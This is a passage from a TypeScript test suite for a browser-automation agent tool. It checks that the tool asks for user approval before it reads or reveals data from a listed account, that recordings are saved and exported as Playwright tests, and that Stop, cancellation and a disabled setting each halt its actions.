      expect(JSON.stringify(next)).not.toContain("Sales: 12\n");
      expect(next.image).toBeNull();
    }
    expect(agent.state().approval).toBeNull();
  });

  it("keeps what was read in mind for the next connection", async () => {
    await tool("open_url", { url: `${ACCOUNT}/` });
    const read = tool("read_text");
    await answerIt("once");
    await read;
    session.stop();
    session = agent.openExternal();
    const away = tool("open_url", { url: `${SHOP}/?q=1` });
    expect((await answerIt("no")).reason).toBe("leaves-account");
    expect((await away).ok).toBe(false);
  });

  it("saves what it did once the user confirms, runs it again, and exports it", async () => {
    driver.elements.set("e1", TAB);
    driver.text = "Published";
    await tool("open_url", { url: `${SHOP}/` });
    await tool("snapshot");
    await tool("click", { ref: "e1" });
    await tool("expect", { text: "Published" });
    const refused = save();
    const card = await answerIt("no");
    expect(card).toMatchObject({ reason: "external-save", canRemember: false });
    expect(card.context.join("\n")).toContain("Overview");
    expect((await refused).ok).toBe(false);
    expect(await library.list()).toEqual([]);

    const saving = save();
    await answerIt("once");
    const saved = await saving;
    const entryId = /id: (\S+)/u.exec(saved.content)?.[1] ?? "";
    expect(await library.get(entryId)).toMatchObject({ kind: "test", name: "Publish it" });

    const written = await session.call(++id, { kind: "export_test", id: entryId, folder, fileName: null });
    expect(written.content).toContain(join(folder, "publish-it.spec.ts"));
    expect(await readFile(join(folder, "publish-it.spec.ts"), "utf8")).toContain("getByRole(\"tab\"");
    const inProfile = await session.call(++id, { kind: "export_test", id: entryId, folder: join(await realpath(dir), "profile"), fileName: null });
    expect(inProfile).toMatchObject({ ok: false, content: expect.stringContaining("profile") as string });

    const short = await library.add({ version: 1, name: "Shows it", kind: "test", description: "", params: [], needsUser: false, steps: [{ do: "open", url: `${SHOP}/` }, { do: "expect", text: "Published" }] });
    const ran = await tool("run_action", { id: short });
    expect(ran).toMatchObject({ ok: true, content: expect.stringContaining("Every step was done") as string });
    expect(ran.content).toContain("ended the recording");
    expect(await save()).toMatchObject({ ok: false });
  });

  it("asks before it tells how an entry ended on a listed account, even one that reads nothing", async () => {
    driver.text = "Sales: 12";
    const check = await library.add({ version: 1, name: "Sales", kind: "test", description: "", params: [{ name: "n" }], needsUser: false, steps: [{ do: "open", url: `${ACCOUNT}/` }, { do: "expect", text: "Sales: {n}" }] });
    const running = tool("run_action", { id: check, values: { n: "12" } });
    // A replay takes its time on a page.
    await vi.waitFor(() => {
      expect(agent.state().approval?.reason).toBe("external-read");
    }, { timeout: 4000 });
    await answerIt("no");
    const result = await running;
    expect(result.ok).toBe(false);
    expect(result.content).not.toContain("Every step");
  });

  it("starts a recording over", async () => {
    await tool("open_url", { url: `${SHOP}/` });
    await session.call(++id, { kind: "new_recording" });
    expect(await save()).toMatchObject({ ok: false, content: expect.stringContaining("Nothing is recorded") as string });
  });

  it("is ended by Stop: what it asked is gone, its tab too, and nothing more is done", async () => {
    await tool("open_url", { url: `${SHOP}/` });
    await tool("snapshot");
    const clicked = tool("click", { ref: "e1" });
    await request();
    agent.stop();
    expect((await clicked).content).toContain("stopped");
    expect(agent.state()).toMatchObject({ running: false, approval: null });
    expect(agent.state().external).toBeUndefined();
    await vi.waitFor(() => {
      expect(released).toEqual([1]);
    });
    expect((await tool("open_url", { url: `${SHOP}/` })).ok).toBe(false);
    expect(opened).toBe(1);
  });

  it("leaves the agent's own task and tab alone", async () => {
    await start();
    expect((await tool("open_url", { url: `${SHOP}/` })).content).toContain("busy");
    link.emit({ type: "done", runId: runId(), text: "Done" });
    await tool("open_url", { url: `${SHOP}/other` });
    expect(opened).toBe(2);
    expect(released).toEqual([]);
    expect(agent.state().ended).not.toBeNull();
    session.stop();
    await vi.waitFor(() => {
      expect(released).toEqual([2]);
    });
  });

  const exportable = () =>
    library.add({ version: 1, name: "Shows it", kind: "test", description: "", params: [], needsUser: false, steps: [{ do: "open", url: `${SHOP}/` }, { do: "expect", text: "Published" }] });

  it("does not carry out a call cancelled while it waited for the run before", async () => {
    let end = (): void => undefined;
    (agent as unknown as { previous: Promise<void> }).previous = new Promise<void>((resolve) => (end = resolve));
    const callId = ++id;
    const opening = session.call(callId, { kind: "browser", name: "open_url", args: { url: `${SHOP}/` } });
    await new Promise((resolve) => setImmediate(resolve));
    session.cancel(callId);
    end();
    expect((await opening).ok).toBe(false);
    expect(driver.done).toEqual([]);
    expect(opened).toBe(0);
  });

  it.each(["stopped", "cancelled"])("writes no export once the call was %s", async (how) => {
    const entryId = await exportable();
    const callId = ++id;
    const get = library.get.bind(library);
    vi.spyOn(library, "get").mockImplementation(async (one) => {
      const entry = await get(one);
      if (how === "stopped") {
        session.stop();
      } else {
        session.cancel(callId);
      }
      return entry;
    });
    expect((await session.call(callId, { kind: "export_test", id: entryId, folder, fileName: null })).ok).toBe(false);
    expect(await readdir(folder)).toEqual([]);
  });

  it("names the file to run also when the folder ends with a slash", async () => {
    const written = await session.call(++id, { kind: "export_test", id: await exportable(), folder: `${folder}/`, fileName: null });
    expect(written.content).toContain("npx playwright test shows-it.spec.ts ");
  });

  it("asks before it shows the address of a request sent to a listed account", async () => {
    driver.elements.set("e1", TAB);
    let sent = false;
    Object.assign(driver.network, {
      mark: () => 0,
      writeSince: () => {
        sent = true;
        return Promise.resolve({ request: { do: "request", answer: "json", extract: [], request: { method: "POST", url: `${ACCOUNT}/api/customers/8812`, headers: {}, body: null, holes: [] } } });
      },
    });
    driver.during = (operation) => {
      if (operation === "act") {
        driver.network.mark = () => 1;
      }
    };
    await tool("open_url", { url: `${SHOP}/` });
    await tool("snapshot");
    await tool("click", { ref: "e1" });
    const showing = session.call(++id, { kind: "show_recording" });
    await vi.waitFor(() => {
      expect(agent.state().approval?.reason).toBe("external-read");
    }, { timeout: 4000 });
    await answerIt("no");
    const shown = await showing;
    expect(sent).toBe(true);
    expect(shown.content).not.toContain("8812");
  });

  it("does nothing while the setting is off", async () => {
    await settings.setMcp(false);
    expect((await tool("open_url", { url: `${SHOP}/` })).ok).toBe(false);
    expect(opened).toBe(0);
  });
});
